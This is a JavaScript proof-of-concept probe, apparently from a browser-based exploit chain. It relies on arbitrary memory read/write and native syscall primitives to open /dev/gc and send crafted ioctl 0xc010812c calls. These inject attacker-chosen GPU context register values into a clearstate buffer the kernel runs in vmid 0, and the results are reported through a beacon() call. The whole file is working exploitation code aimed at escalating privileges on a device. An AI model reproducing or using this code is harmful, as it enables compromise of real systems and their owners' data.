// probe286 — C5 clearstate patch (0xc010812c): user-chosen context registers
// injected into the global clearstate IB, which the kernel submits in vmid 0.
// R0: open("/dev/gc", O_RDWR)
// R1: P7.1 ioctl(gc, 0xc010812c, {va=0,count=0})            -> expect 0 (no-op)
// R2: P7.2 ioctl(gc, 0xc010812c, {va=&one,count=1}), one={0,0}        -> reg 0xA000=0
// R3: P7.3 ioctl(gc, 0xc010812c, {va=&cb,count=1}),  cb={0x318,0x41414141}
//         -> context reg 0xA318 (CB_COLOR0_BASE) = 0x41414141.
// If R3 returns 0 but the browser later dies, the patched register reached a
// draw -> the vmid-0 context-register write is live. If nothing happens, the
// patch is inert until a draw (expected; no readback exists).
globalThis.POC_ROUNDS = 4;
globalThis.POC_QUIET = false;

const P286_PATCH = 0xc010812c;

let P286_path = 0, P286_b0 = 0, P286_b1 = 0, P286_b2 = 0, P286_one = 0, P286_cb = 0;
let P286_fd = -1;
let P286_r = [-2, -2, -2];
let P286_e = [-2, -2, -2];

function P286_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P286_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function P286_err(ptrBig) {
  if (ptrBig === null || ptrBig <= 0n || ptrBig > BigInt(Number.MAX_SAFE_INTEGER)) return -1;
  try { return read_uint32(read_memory(Number(ptrBig), 4, 'P286_E'), 0); } catch (e) { return -3; }
}
function P286_patch_struct(buf, va, count) {
  write64(buf, BigInt(va));
  write32(buf + 8, count);
  write32(buf + 0xc, 0);
}
function poc_prepare() {
  P286_path = P286_str('/dev/gc');
  P286_one = malloc(0x10);
  write32(P286_one + 0, 0);        // reg_idx 0
  write32(P286_one + 4, 0);        // value 0
  P286_cb = malloc(0x10);
  write32(P286_cb + 0, 0x318);     // CB_COLOR0_BASE index
  write32(P286_cb + 4, 0x41414141); // value
  P286_b0 = malloc(0x10);
  P286_b1 = malloc(0x10);
  P286_b2 = malloc(0x10);
  P286_patch_struct(P286_b0, 0, 0);
  P286_patch_struct(P286_b1, P286_one, 1);
  P286_patch_struct(P286_b2, P286_cb, 1);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P286_path, 2], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const buf = round === 1 ? P286_b0 : round === 2 ? P286_b1 : P286_b2;
  return [
    { rax: 54, address: t.syscall_wrapper, args: [P286_fd, P286_PATCH, buf], tag: 'p7.' + round },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() {
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    const v = P286_prev(1);
    P286_fd = v === null ? -1 : Number(v);
  } else {
    P286_r[round - 1] = P286_prev(1) === null ? -2 : Number(P286_prev(1));
    P286_e[round - 1] = P286_err(P286_prev(2));
  }
  return round + 1 >= 4;
}
function poc_finish() {
  beacon('P286', `fd=${P286_fd}|p1=${P286_r[0]}/e${P286_e[0]}|p2=${P286_r[1]}/e${P286_e[1]}|p3=${P286_r[2]}/e${P286_e[2]}|one=0x${P286_one.toString(16)}|cb=0x${P286_cb.toString(16)}`);
}
